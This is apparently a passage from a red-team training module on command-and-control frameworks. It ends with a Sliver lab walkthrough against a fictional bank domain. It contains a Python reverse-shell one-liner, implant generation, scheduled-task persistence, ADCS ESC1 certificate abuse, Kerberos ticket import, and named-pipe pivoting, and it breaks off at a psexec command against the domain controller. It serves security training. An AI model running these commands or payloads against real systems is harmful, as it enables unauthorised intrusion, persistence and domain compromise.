<!-- htb-academy-module: 544 -->

# C2 Crash Course
---

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Students who have taken the <a href="https://academy.hackthebox.com/preview/certifications/htb-certified-active-directory-pentesting-expert">CAPE</a> or <a href="https://academy.hackthebox.com/path/preview/active-directory-penetration-tester">Active Directory Penetration Tester Job Role Path</a> should already be familiar with C2 frameworks and <a href="https://github.com/bishopfox/sliver">Sliver</a> specifically. This section serves as a refresher for those students, as well as a crash course for others to ensure a baseline understanding for the rest of this module.
    </p>
  </div>
</div>

**Question**: What does this Python one-liner do?

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("56.174.232.84",8000));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/sh")
```

Most of you will very quickly recognize this as a basic `TCP reverse shell`. It connects back to an attacker's listener (e.g., [ncat](https://nmap.org/ncat/)), pipes [STDIN/STDOUT/STDERR](https://en.wikipedia.org/wiki/Standard_streams) over a raw TCP socket, and spawns a [pseudo-terminal](https://docs.python.org/3/library/pty.html) to allow for remote control.

Reverse shells get the job done in CTFs, exploit proofs-of-concept, and brief initial access scenarios. However, they fall short in longer engagements, where it is necessary to maintain control over an extended period of time while evading detection. This is where `command and control (C2) frameworks` come in.

`C2 frameworks` are platforms designed for red teams to manage multiple compromised machines simultaneously. They enable operators to issue commands, route traffic through segmented internal networks, blend into legitimate network activity, and survive network interruptions. Above all, they are built with `resilience` and `stealth` in mind.

There are many terms and concepts pertaining to C2 frameworks that you will frequently come across, several of which are outlined below.

#### Team Server

Most mature C2 frameworks allow multiple red team operators to collaborate in real time. The `team server` is the centralized C2 server that operators connect to, and it is where listeners are managed, implants are controlled, and logs are collected.

![](images/module-544-007.png)

#### Listener

A `listener` is a server-side component bound to a specific protocol and port (e.g., HTTPS on `443/tcp`) that waits for incoming implant check-ins and manages their connections. C2 servers can run multiple listeners across different protocols simultaneously.

![](images/module-544-006.png)

#### Implant

An `implant` is a software payload deployed and executed on a compromised host to `maintain persistent access` and carry out post-exploitation actions. It periodically communicates with the team server through a listener, retrieving queued tasks and returning execution output.

![](images/module-544-005.png)

#### Beaconing

`Beaconing` is a communication pattern. As opposed to keeping a constant and noisy connection open between the implant and the C2 server, most implants `"sleep"` for a set interval, ranging from seconds to days, wake up to ask the C2 server if there are any pending tasks, execute them, send the output, and then repeat the cycle.

`Sleep` and `jitter` are common variables used to control the beaconing behavior of an implant. Sleep refers to the `interval` between check-ins, and jitter is a modifier used to `randomize` said interval to avoid obvious/regular network traffic patterns. For example, in Sliver, a `60-second sleep with 15-second jitter` will cause the implant to check in somewhere between `60 and 75 seconds`, so that defenders do not notice an obvious "heartbeat". 

![](images/module-544-004.png)

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> <a href="https://www.cobaltstrike.com/">Cobalt Strike</a>'s implant is called "Beacon", and as a result, you will often hear implants referred to as beacons, even in the context of other C2 frameworks.
    </p>
  </div>
</div>

#### Pivoting

`Pivoting` is the process of chaining and routing C2 traffic through an existing implant to reach the team server. This enables operators to control implants on segmented internal hosts that lack direct internet access or sit behind strict firewall rules.

![](images/module-544-003.png)

#### Beacon Object Files (BOFs)

`Beacon Object Files (BOFs)` are compiled [Common Object File Format (COFF)](https://wiki.osdev.org/COFF) object files that implants execute directly within their own memory space, eliminating the need to drop executables to disk. Originally introduced in [Cobalt Strike 4.1](https://www.cobaltstrike.com/blog/cobalt-strike-4-1-the-mark-of-injection), the format is now supported across most modern C2 frameworks, with extensive open-source collections available such as TrustedSec's [Situational Awareness](https://github.com/trustedsec/cs-situational-awareness-bof) repository.

![](images/module-544-002.png)

#### Staged/Stageless Payloads

Implants can be delivered to target machines in two primary ways. `Stageless` payloads package the entire implant into a single self-contained file, whereas `staged` payloads rely on a minimal initial stub (`stage 1`) to retrieve and execute the larger, full-featured implant (`stage 2`). Staging keeps the initial footprint small at the cost of an additional, potentially detectable network request.

Because default payload formats and delivery mechanisms are heavily signatured by AV/EDR vendors, red teams typically develop custom `loaders` engineered to execute implants in memory while evading detection.

![](images/module-544-001.png)

## C2 Frameworks

There are numerous C2 frameworks available, both open-source and commercial. Mature red teams often rely on commercial options such as `Cobalt Strike`, though open-source alternatives can be just as capable, especially when paired with custom evasive modifications. The table below lists several of the most common options in the current landscape, in no particular order.

| Framework | License | Targets | Implant Language | Protocols | Key Features |
|---|---|---|---|---|---|
| [Sliver](https://github.com/bishopfox/sliver) | Open-source | Windows, Linux, macOS | Go | mTLS, [WireGuard](https://www.wireguard.com/), HTTP/S, DNS, TCP, SMB | [Sliver Armory](https://github.com/sliverarmory), BOF/.NET support, Beacons and Sessions |
| [Empire](https://github.com/BC-SECURITY/Empire) | Open-source | Windows, Linux, macOS | PowerShell, Python, C#, Go | HTTP/S, malleable HTTP, SMB | Starkiller web GUI, 400+ built-in modules |
| [AdaptixC2](https://github.com/Adaptix-Framework/AdaptixC2) | Open-source | Windows, Linux, macOS | C/C++/Go | HTTP/S, DNS/DoH, mTLS, TCP, SMB | [AxScript engine](https://adaptix-framework.gitbook.io/adaptix-framework/development/axscript), SOCKS proxying, GUI |
| [Mythic](https://github.com/its-a-feature/mythic) | Open-source | Windows, Linux, macOS | Modular | Modular | Docker-based microservices, extensive ecosystem |
| [Cobalt Strike](https://www.cobaltstrike.com/) | Commercial | Windows | C/C++ | HTTP/S, DNS, TCP, SMB, Custom | `Industry standard`, Malleable C2, Aggressor Script |
| [Brute Ratel C4](https://bruteratel.com/) | Commercial | Windows | C/ASM | HTTP/S, DNS/DoH, TCP, SMB, Custom | Heavy EDR evasion focus, sleep masking, indirect syscalls |
| [Havoc Professional](https://infinitycurve.org/products/havoc-professional) | Commercial | Windows, Linux | C/ASM | HTTP, DNS/DoH, TCP, SMB, Custom | Kaine-kit stealth agent, in-memory PE execution |

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Havoc is listed as a commercial C2 framework in the table above. While a popular <a href="https://github.com/HavocFramework/Havoc">open-source edition</a> exists, it is excluded here because the repository was archived in February of 2026.
    </p>
  </div>
</div>

## Sliver

[Sliver](https://github.com/bishopfox/sliver) is one of the most widely adopted open-source C2 frameworks due to its extensive feature set and active maintenance. As such, it serves as the reference framework for the remainder of this module.

#### Communication Protocols

Sliver natively supports communication over various protocols, including `mTLS`, `HTTP/S`, `DNS`, and `WireGuard`. Over any of these, an implant can run in one of two modes: as a `beacon`, which checks in asynchronously at set intervals, or as an interactive `session`, which holds a real-time connection open (like a reverse shell). Beacons can be promoted to sessions on demand with the `interactive` command. Pivoting is done via standard `TCP` and [SMB named pipes](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wpo/4de75e21-36fd-440a-859b-75accc74487c), and requires an interactive session.

#### Armory

[Sliver Armory](https://github.com/sliverarmory) is an officially maintained package manager and repository of [aliases and extensions](https://sliver.sh/docs/?name=Aliases%20and%20Extensions):

- `Aliases` are third-party tools (such as .NET assemblies and shared libraries) wrapped so they can be executed like native Sliver commands.
- `Extensions` are shared libraries injected dynamically into the implant's process to grant new capabilities without dropping executables to disk, primarily used to execute BOFs/COFFs in memory.

#### MCP/AI Integration

Sliver has begun exposing its functionalities to LLM agents via the [Model Context Protocol (MCP)](https://modelcontextprotocol.io/). At the time of this writing, the [built-in MCP capability](https://sliver.sh/docs/?name=MCP) is still experimental, though the idea is to eventually have AI agents perform routine operator tasks through a well-designed tool interface.

#### Logging

Sliver provides comprehensive logging across both server and client components:

- [Audit Log](https://sliver.sh/docs/?name=Audit%20Log): Located on the team server (`~/.sliver/logs`), the audit log contains every command executed by every operator, along with timestamps.
- `Client Logs`: By default, the Sliver client records terminal output locally on the operator's machine (`~/.sliver-client/logs/console`).

#### Traffic Profiles

Sliver allows operators to customize HTTP/S traffic via [HTTPS C2 Profiles](https://sliver.sh/docs/?name=HTTPS+C2#modifying-c2-traffic), including altering URIs, user-agents, headers, and response bodies.

## Practical Demonstration

Let us run through a very brief demo to get some hands-on experience with C2/Sliver. Note that the focus is on the `C2 workflow`, and not on individual techniques.

#### Lab Reference

Consider a target Active Directory environment (`ad.greycliffbank.com`) consisting of two hosts: `WRK01` (a domain-joined workstation) and `DC01` (the domain controller). For this scenario, valid credentials and RDP access to `WRK01` are already obtained as `GREYCLIFFBANK\e.jones`.

| Name | IP | Internal IP | Access | User | Password |
| -- | -- | -- | -- | -- | -- |
| `rti-sliver` | DHCP | `172.16.0.10` | SSH | `htb-student` | `redteaminfra` |
| `DC01` | - | `172.16.10.10` | - | - | - |
| `WRK01` | DHCP | `172.16.10.20` | RDP | `GREYCLIFFBANK\e.jones` | `Greycliff2026!` |

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> DHCP IP addresses (<code>10.129.0.0/16</code>) are intended to be used to reach lab machines from pwnbox. Use the internal IP address (<code>172.16.0.0/16</code>) for inter-machine communication.
    </p>
  </div>
</div>

#### Configuring Sliver

First, let us SSH into the Sliver server as `htb-student` and create a new operator profile/config (use the server's IP address in the command). The [new-operator](https://sliver.sh/docs/?name=Multi-player%20Mode) command is used to generate a client configuration file containing the certificates and token needed to authenticate to the team server.

```shell
sudo -s
/root/sliver-server

...SNIP...

[server] sliver > new-operator -n htb-student -P all -l 10.129.245.240

[*] Generating new client certificate, please wait ... 
[*] Saved new client config to: /home/htb-student/htb-student_10.129.245.240.cfg

cat htb-student_10.129.245.240.cfg 
{"operator":"htb-student","lhost":"10.129.245.240","lport":31337,"token":"671884b9d17697ec08164e02f450fdb569585799477934fc02a1dc37c1980504","ca_certificate":"-----BEGIN CERTIFICATE-----\nMIIB2jCCAWGgAwIBAgIRALQOsYSVF78XzjcW1xfy/H0wCgYIKoZIzj0EAwMwFDES\nMBAGA1UEAxMJb3BlcmF0b3JzMB4XDTI2MDQyMjIyMzAxMFoXDTI5MDQyMTIyMzAx\nMFowFDESMBAGA1UEAxMJb3BlcmF0b3JzMHYwEAYHKoZIzj0CAQYFK4EEACIDYgAE\nMJH3Rp7ChVI5TLphj1zTNzzoX4iRmGCNiNPmF/krHe1UDsJLeTQNjSdDX+/BDERN\ncmQbKoiMRCQE65cqq+trtkUd9NYwOUihQusrhBBnsiIytVMRA1bOHm9tesydTNAu\no3cwdTAOBgNVHQ8BAf8EBAMCAqQwHQYDVR0lBBYwFAYIKwYBBQUHAwEGCCsGAQUF\nBwMCMA8GA1UdEwEB/wQFMAMBAf8wHQYDVR0OBBYEFKFdvEjTXjyD7+hGZd8v1SGT\nlUKMMBQGA1UdEQQNMAuCCW9wZXJhdG9yczAKBggqhkjOPQQDAwNnADBkAjBb6rwm\nWTYzK0qCv2OoL5KrTOXpBC9F0x9dwcKOPRZTPk/ShLK/f+V/Mhu/8DikdGYCMCOn\ndQFIJHb3DTIdC8YiliCVDN2iqj1JFHnj/WoxdDufVb/6jyWadVZtps2r6/Y4vQ==\n-----END CERTIFICATE-----\n","private_key":"-----BEGIN EC PRIVATE KEY-----\nMHcCAQEEIBSpqh+CYZ7x1tm1U7ShBkdhSDwkwZ7JFUnaEY8uV54SoAoGCCqGSM49\nAwEHoUQDQgAEqSYbRY4E4IkfvRM/K6pM6Hfsj3L3qCdJRkA5np6RCyPWgRvlIbeS\n3OT3oYMaaVeVE5qjK1wT7rqoyY22rIMP2w==\n-----END EC PRIVATE KEY-----\n","certificate":"-----BEGIN CERTIFICATE-----\nMIIBkDCCARegAwIBAgIRAIov1JLP7cIlvKvIax57GEowCgYIKoZIzj0EAwMwFDES\nMBAGA1UEAxMJb3BlcmF0b3JzMB4XDTI2MDMwMjE5MTAwNloXDTI4MDMwMTE5MTAw\nNlowFjEUMBIGA1UEAxMLaHRiLXN0dWRlbnQwWTATBgcqhkjOPQIBBggqhkjOPQMB\nBwNCAASpJhtFjgTgiR+9Ez8rqkzod+yPcveoJ0lGQDmenpELI9aBG+Uht5Lc5Peh\ngxppV5UTmqMrXBPuuqjJjbasgw/bo0gwRjAOBgNVHQ8BAf8EBAMCBaAwEwYDVR0l\nBAwwCgYIKwYBBQUHAwIwHwYDVR0jBBgwFoAUoV28SNNePIPv6EZl3y/VIZOVQoww\nCgYIKoZIzj0EAwMDZwAwZAIwEVshi8rL6xhFdRg1S8NYRoAZBnZdKqVrv6ks/+ow\nXWKLF+O3xl5caAl/FWb2+9olAjAsEp5MLIwL3989hfZM7dPVPrvGOKxgqGwUaVPK\n2sKVEASGArMM2fPRQt9fNqdt1EE=\n-----END CERTIFICATE-----\n"}
```

Next, download the Sliver client to your attack host (or `pwnbox`), then use it to connect to the server using the operator profile we generated.

```shell
vim htb-student.cfg
curl -L https://github.com/BishopFox/sliver/releases/download/v1.7.9/sliver-client_linux-amd64 -o sliver-client
chmod +x ./sliver-client
./sliver-client --config htb-student.cfg 
                                                    
 ███████╗██╗     ██╗██╗   ██╗███████╗██████╗ 
 ██╔════╝██║     ██║██║   ██║██╔════╝██╔══██╗
 ███████╗██║     ██║██║   ██║█████╗  ██████╔╝
 ╚════██║██║     ██║╚██╗ ██╔╝██╔══╝  ██╔══██╗
 ███████║███████╗██║ ╚████╔╝ ███████╗██║  ██║
 ╚══════╝╚══════╝╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═╝
                                                    
All hackers gain improvise
[*] Server v1.7.9 - 6cf3ad78bdc6eed799186194e6f4e6fd662dcd8c
[*] Welcome to the sliver shell, please type 'help' for options

[10.129.245.240] sliver >
```

Once connected, download and install the [Sliver Armory](https://github.com/sliverarmory) Note that these extensions are stored client-side.

```shell
[10.129.245.240] sliver > armory install all

[*] Installing extension 'mimikatz' (v0.0.1) ... 
[*] Installing extension 'c2tc-lapsdump' (v0.0.11) ... 
[*] Installing extension 'coff-loader' (v1.0.16) ... 
[*] Installing extension 'sa-driversigs' (v0.0.32) ... 
[*] Installing extension 'NtQueueApcThread Inject (Injection)' (v0.1.8) ... 
...SNIP...
```

#### Initial Access

Generate an HTTP implant for `WRK01` with a `10-second sleep` and `symbol obfuscation disabled` (Defender is disabled on the lab hosts for this exercise). Because Sliver assigns each implant a random name, yours will likely not be called `LOVELY_WALL`. Remember to substitute the Sliver server's internal IP address in the command.

```shell
[10.129.245.240] sliver > generate beacon -a amd64 -f exe -o windows -b http://172.16.0.10 -S 10 -l

[*] Generating new windows/amd64 beacon implant binary (10s)
[!] Symbol obfuscation is disabled
[*] Build completed in 1m26s
[*] Implant saved to /home/william/Sliver/LOVELY_WALL.exe
```

Next, we need to start an HTTP listener on port `80/tcp` on the Sliver server to receive incoming callbacks from the implant.

```shell
[10.129.245.240] sliver > http -d http://172.16.0.10

[*] Starting HTTP http://172.16.0.10:80 listener ...
[*] Successfully started job #1
```

With the listener running, let us connect to `WRK01` via RDP and transfer the generated implant onto the host (your local working directory is mapped to a virtual `htb` drive in the command below).

```shell
xfreerdp /v:10.129.203.180 /d:ad.greycliffbank.com /u:'e.jones' /p:'Greycliff2026!' /dynamic-resolution /drive:htb,"$(pwd)"
```

Once the implant is transferred, double-click it to execute it, and you should see a new beacon check-in appear on the Sliver server. From there, you can use the `beacons` command to list active beacons and run `use` to interact with one. Within the context of a specific beacon or session, the `info` command displays host details such as the hostname, current user, and operating system version.

![](images/module-544-008.gif)

#### Persistence

Now that we have established a foothold on `WRK01`, one of our first priorities as operators is setting up persistence so that access can be maintained even if the current session is lost. A classic technique for this is leveraging `scheduled tasks`.

For example, let us create a scheduled task that launches our implant each time `e.jones` logs on to the machine. To register the task, we will use the [powerchell](https://github.com/sliverarmory/PowerChell) extension from the Sliver Armory, which executes PowerShell commands directly in memory within a custom unmanaged runspace.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Make sure to change the path referenced within the command to point to the implant you uploaded.
    </p>
  </div>
</div>

```shell
[10.129.245.240] sliver (LOVELY_WALL) > powerchell -- -c "Register-ScheduledTask -TaskName 'Persistence' -Action (New-ScheduledTaskAction -Execute 'C:\Users\e.jones\Desktop\LOVELY_WALL.exe') -Trigger (New-ScheduledTaskTrigger -AtLogOn -User 'GREYCLIFFBANK\e.jones') -Principal (New-ScheduledTaskPrincipal -UserId 'GREYCLIFFBANK\e.jones' -LogonType Interactive)"

[*] Tasked beacon LOVELY_WALL (ca2ea4ba)
[+] LOVELY_WALL completed task ca2ea4ba
[*] Successfully executed powerchell
[*] Got output:
[*] Command: Register-ScheduledTask -TaskName 'Persistence' -Action (New-ScheduledTaskAction -Execute 'C:\Users\e.jones\Desktop\LOVELY_WALL.exe') -Trigger (New-ScheduledTaskTrigger -AtLogOn -User 'GREYCLIFFBANK\e.jones') -Principal (New-ScheduledTaskPrincipal -UserId 'GREYCLIFFBANK\e.jones' -LogonType Interactive)
[*] Output:
MSFT_ScheduledTask (TaskName = "Persistence", TaskPath = "\")

[*] PowerChell executed successfully.
```

Tasks are retrieved and executed asynchronously, so it may take a minute to get a response from the implant. You can always check on the status of issue commands with the `tasks` command, and view command output with the `tasks fetch` subcommand.

```shell
[10.129.245.240] sliver (LOVELY_WALL) > tasks

 ID         State       Message Type        Created                         Sent                            Completed                     
========== =========== =================== =============================== =============================== ===============================
 9ddd7835   completed   RegisterExtension   Mon, 30 Nov 2026 13:03:18 PST   Mon, 30 Nov 2026 13:03:20 PST   Mon, 30 Nov 2026 13:03:26 PST 
 ca2ea4ba   completed   CallExtension       Mon, 30 Nov 2026 13:03:18 PST   Mon, 30 Nov 2026 13:03:20 PST   Mon, 30 Nov 2026 13:03:31 PST 
 f7f5f104   completed   RegisterExtension   Mon, 30 Nov 2026 13:01:57 PST   Mon, 30 Nov 2026 13:02:01 PST   Mon, 30 Nov 2026 13:02:02 PST 
 dca1fdc3   completed   CallExtension       Mon, 30 Nov 2026 13:01:57 PST   Mon, 30 Nov 2026 13:02:01 PST   Mon, 30 Nov 2026 13:02:07 PST 
 0b992a93   completed   Reconfigure         Mon, 30 Nov 2026 13:01:39 PST   Mon, 30 Nov 2026 13:02:01 PST   Mon, 30 Nov 2026 13:02:02 PST 


[10.129.245.240] sliver (LOVELY_WALL) > tasks fetch ca2ea4ba

+------------------------------------------------------+
| Beacon Task   | ca2ea4ba-e5f3-47ec-a6ef-7bd172b19964 |
+---------------+--------------------------------------+
| State         | ✅ Completed                         |
| Description   | CallExtensionReq                     |
| Created       | Mon, 30 Nov 2026 13:03:18 PST        |
| Sent          | Mon, 30 Nov 2026 13:03:20 PST        |
| Completed     | Mon, 30 Nov 2026 13:03:31 PST        |
| Request Size  | 394 B                                |
| Response Size | 433 B                                |
+------------------------------------------------------+

[*] Successfully executed 
[*] Got output:
[*] Command: Register-ScheduledTask -TaskName 'Persistence' -Action (New-ScheduledTaskAction -Execute 'C:\Users\e.jones\Desktop\LOVELY_WALL.exe') -Trigger (New-ScheduledTaskTrigger -AtLogOn -User 'GREYCLIFFBANK\e.jones') -Principal (New-ScheduledTaskPrincipal -UserId 'GREYCLIFFBANK\e.jones' -LogonType Interactive)
[*] Output:
MSFT_ScheduledTask (TaskName = "Persistence", TaskPath = "\")

[*] PowerChell executed successfully.
```

If everything worked, we should now get a new beacon connection every time `e.jones` logs on to the machine.

![](images/module-544-009.gif)

#### Privilege Escalation

After we have established persistence, let us imagine we conducted our reconnaissance and discovered that there is an [ADCS](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/active-directory-certificate-services-overview) certificate template vulnerable to [ESC1](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc1-misconfigured-client-authentication) (check out our [ADCS Attacks](https://academy.hackthebox.com/course/preview/adcs-attacks) module if you are unfamiliar).

We can use the [certify](https://github.com/sliverarmory/certify) alias from the Sliver Armory to enumerate and exploit this vulnerability, resulting in an issued certificate for the Domain Administrator user.

```shell
[10.129.245.240] sliver (LOVELY_WALL) > certify enum-templates --filter-vulnerable

[*] Tasked beacon LOVELY_WALL (c608ac85)
[+] LOVELY_WALL completed task c608ac85
[*] certify output:

   _____          _   _  __          
  / ____|        | | (_)/ _|         
 | |     ___ _ __| |_ _| |_ _   _    
 | |    / _ \ '__| __| |  _| | | |   
 | |___|  __/ |  | |_| | | | |_| |   
  \_____\___|_|   \__|_|_|  \__, |   
                             __/ |   
                           |___./   
v2.0.0                         

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=ad,DC=greycliffbank,DC=com'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.
[X] AuthWithChannelBinding HTTP request for URL 'http://DC01.ad.greycliffbank.com/certsrv/' failed with error: An error occurred while sending the request.
[X] AuthWithChannelBinding HTTP request for URL 'https://DC01.ad.greycliffbank.com/certsrv/' failed with error: An error occurred while sending the request.

...SNIP...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : ESC1
    Enabled                               : True
    Publishing CAs                        : DC01.ad.greycliffbank.com\DC01
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : ENROLLEE_SUPPLIES_SUBJECT
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
    Manager Approval Required             : False
    Authorized Signatures Required        : 0
    Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Vulnerabilities
      ESC1                                : The template has a client authentication EKU and allows enrollees to supply subject.
    Permissions
      Enrollment Permissions
        Enrollment Rights           : GREYCLIFFBANK\Domain Admins        S-1-5-21-3308295626-2485611947-203555771-512
                                      GREYCLIFFBANK\Domain Users         S-1-5-21-3308295626-2485611947-203555771-513
                                      GREYCLIFFBANK\Enterprise Admins    S-1-5-21-3308295626-2485611947-203555771-519
      Object Control Permissions
        Owner                       : GREYCLIFFBANK\Administrator        S-1-5-21-3308295626-2485611947-203555771-500
        Write Owner                 : GREYCLIFFBANK\Administrator        S-1-5-21-3308295626-2485611947-203555771-500
                                      GREYCLIFFBANK\Domain Admins        S-1-5-21-3308295626-2485611947-203555771-512
                                      GREYCLIFFBANK\Enterprise Admins    S-1-5-21-3308295626-2485611947-203555771-519
        Write Dacl                  : GREYCLIFFBANK\Administrator        S-1-5-21-3308295626-2485611947-203555771-500
                                      GREYCLIFFBANK\Domain Admins        S-1-5-21-3308295626-2485611947-203555771-512
                                      GREYCLIFFBANK\Enterprise Admins    S-1-5-21-3308295626-2485611947-203555771-519
        Write Property              : GREYCLIFFBANK\Administrator        S-1-5-21-3308295626-2485611947-203555771-500
                                      GREYCLIFFBANK\Domain Admins        S-1-5-21-3308295626-2485611947-203555771-512
                                      GREYCLIFFBANK\Enterprise Admins    S-1-5-21-3308295626-2485611947-203555771-519

Certify completed in 00:00:05.0170569

[10.129.245.240] sliver (LOVELY_WALL) > certify request --ca DC01.ad.greycliffbank.com\\DC01 --template ESC1 --upn Administrator

[*] Tasked beacon LOVELY_WALL (8e391956)
[+] LOVELY_WALL completed task 8e391956
[*] certify output:

   _____          _   _  __          
  / ____|        | | (_)/ _|         
 | |     ___ _ __| |_ _| |_ _   _    
 | |    / _ \ '__| __| |  _| | | |   
 | |___|  __/ |  | |_| | | | |_| |   
  \_____\___|_|   \__|_|_|  \__, |   
                             __/ |   
                           |___./   
v2.0.0                         

[*] Action: Request a certificate

[*] Current user context    : GREYCLIFFBANK\e.jones
[*] No subject name specified, using current context as subject.

[*] Template                : ESC1
[*] Subject                 : CN=Elena Jones, CN=Users, DC=ad, DC=greycliffbank, DC=com
[*] Subject Alt Name(s)     : Administrator

[*] Certificate Authority   : DC01.ad.greycliffbank.com\DC01
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 4

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqhkiG9w0BBwGggCSABI...SNIP...

Certify completed in 00:00:04.3746934
```

With a valid certificate, we can use [rubeus](https://github.com/sliverarmory/Rubeus) from the Armory to request and import a TGT into our implant.

```shell
[10.129.245.240] sliver (LOVELY_WALL) > rubeus -i -- asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZI...SNIP... /ptt /show

[*] Tasked beacon LOVELY_WALL (361fa49d)
[+] LOVELY_WALL completed task 361fa49d
[*] rubeus output:

  ______        _                      
 (_____ \      | |                     
  _____) )_   _| |__  _____ _   _  ___ 
 |  __  /| | | |  _ \| ___ | | | |/___)
 | |  \ \| |_| | |_) ) ____| |_| |___ |
 |_|   |_|____/|____/|_____)____/(___/

 v2.3.2 

[*] Action: Ask TGT

[*] Got domain: ad.greycliffbank.com
[*] Using PKINIT with etype rc4_hmac and subject: CN=Elena Jones, CN=Users, DC=ad, DC=greycliffbank, DC=com 
[*] Building AS-REQ (w/ PKINIT preauth) for: 'ad.greycliffbank.com\Administrator'
[*] Using domain controller: 172.16.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGvDCCBrigAwIBBa...SNIP...

[+] Ticket successfully imported!

  ServiceName              :  krbtgt/ad.greycliffbank.com
  ServiceRealm             :  AD.GREYCLIFFBANK.COM
  UserName                 :  Administrator (NT_PRINCIPAL)
  UserRealm                :  AD.GREYCLIFFBANK.COM
  StartTime                :  11/30/2026 1:19:17 PM
  EndTime                  :  11/30/2026 11:19:17 PM
  RenewTill                :  12/7/2026 1:19:17 PM
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  0w9fwucoAAePHpTdUKqLHQ==
  ASREP (key)              :  D80B28BEE2BC469739D930DEAFFEE687
```

With the ticket imported, we can confirm domain admin access by listing the contents of `C:\` on the domain controller (`DC01`).

```shell
[10.129.245.240] sliver (LOVELY_WALL) > ls //dc01/c$

[*] Tasked beacon LOVELY_WALL (374b676e)
[+] LOVELY_WALL completed task 374b676e

\\dc01\c$\ (15 items, 704.0 MiB)
================================
drwxrwxrwx  $Recycle.Bin               <dir>      Wed Nov 04 11:37:27 -0800 2026
drwxrwxrwx  .                          <dir>      Wed Nov 25 22:01:54 -0800 2026
-rw-rw-rw-  bootTel.dat                80 B       Fri Nov 20 15:59:29 -0800 2026
drwxrwxrwx  Config.Msi                 <dir>      Wed Oct 06 06:26:27 -0800 2021
?rw-rw-rw-  Documents and Settings     0 B        Wed Oct 06 12:38:04 -0800 2021
-rw-rw-rw-  pagefile.sys               704.0 MiB  Mon Nov 30 12:42:12 -0800 2026
drwxrwxrwx  PerfLogs                   <dir>      Fri Feb 25 08:20:48 -0800 2022
dr-xr-xr-x  Program Files              <dir>      Wed Oct 06 12:50:50 -0800 2021
drwxrwxrwx  Program Files (x86)        <dir>      Sat Sep 15 01:06:10 -0800 2018
drwxrwxrwx  ProgramData                <dir>      Fri Nov 06 12:20:47 -0800 2026
drwxrwxrwx  Recovery                   <dir>      Wed Nov 04 11:17:33 -0800 2026
drwxrwxrwx  System Volume Information  <dir>      Wed Nov 04 15:40:48 -0800 2026
drwxrwxrwx  Temp                       <dir>      Sat Mar 19 02:56:47 -0800 2022
dr-xr-xr-x  Users                      <dir>      Wed Nov 04 11:37:21 -0800 2026
drwxrwxrwx  Windows                    <dir>      Wed Nov 04 16:35:01 -0800 2026
```

#### Lateral Movement to DC01

As there is no firewall in place, we could simply launch an implant on `DC01` that connects back to our server directly, but for demonstration purposes, let us use an `SMB named pipe` pivot instead. This will route C2 traffic from `DC01` through our existing implant running on `WRK01` over SMB, meaning `DC01` will never speak with our C2 server directly.

![](images/module-544-010.png)

As mentioned earlier, Sliver pivots require `interactive` sessions, so we will use the `interactive` command within our beacon to make the switch, followed by the `use` command to select the resulting session before creating our named pipe listener.

```shell
[10.129.245.240] sliver (LOVELY_WALL) > interactive

[*] Using beacon's active C2 endpoint: http://172.16.0.10
[*] Tasked beacon LOVELY_WALL (458ad4ef)
[*] Session c1f8464e LOVELY_WALL - 172.16.10.20:58426 (WRK01) - windows/amd64 - Mon, 30 Nov 2026 13:21:07 PST

[10.129.245.240] sliver (LOVELY_WALL) > use

┃ Select a session or beacon:
┃ > SESSION  c1f8464e  LOVELY_WALL  172.16.10.20:58426  WRK01  GREYCLIFFBANK\e.jones  windows/amd64
┃   BEACON   485f486e  LOVELY_WALL  172.16.10.20:58319  WRK01  GREYCLIFFBANK\e.jones  windows/amd64

↑ up • ↓ down • / filter • enter submit

[*] Active session LOVELY_WALL (c1f8464e-d598-42c5-81ed-bd7a639ba389)

[10.129.245.240] sliver (LOVELY_WALL) > pivots named-pipe -a -b academy

[*] Started named pipe pivot listener \\.\pipe\academy with id 1
```

You can use the `pivots` command within the context of a session to list active pivot listeners and see how many implants are routing traffic through each one:

```shell
[10.129.245.240] sliver (LOVELY_WALL) > pivots

 ID   Protocol     Bind Address       Number Of Pivots 
==== ============ ================== ==================
  1   Named Pipe   \\.\pipe\academy                  0
```

Next, we will generate a `service` implant configured to connect to the named pipe, then use the built-in `psexec` command to execute it on `DC01` as `NT AUTHORITY\SYSTEM`. Again, your implant will most likely have a different name than `LUCKY_ABOLISHMENT`:

```shell
[10.129.245.240] sliver (LOVELY_WALL) > background

[*] Background ...

[10.129.245.240] sliver > generate -a amd64 -o windows -f service -l -p wrk01/pipe/academy

[*] Generating new windows/amd64 implant binary
[!] Symbol obfuscation is disabled
[*] Build completed in 15s
[*] Implant saved to /home/william/Sliver/LUCKY_ABOLISHMENT.exe

[10.129.245.240] sliver > use

[*] Active session LOVELY_WALL (c1f8464e-d598-42c5-81ed-bd7a639ba389)

[10.129.245.240] sliver (LOVELY_WALL) > psexec --binpath C:\\ --custom-exe /home/william/Sliver/LUCKY_ABOLISHMENT.exe -d JumpService -s JumpService dc01.ad.greycliffbank.com

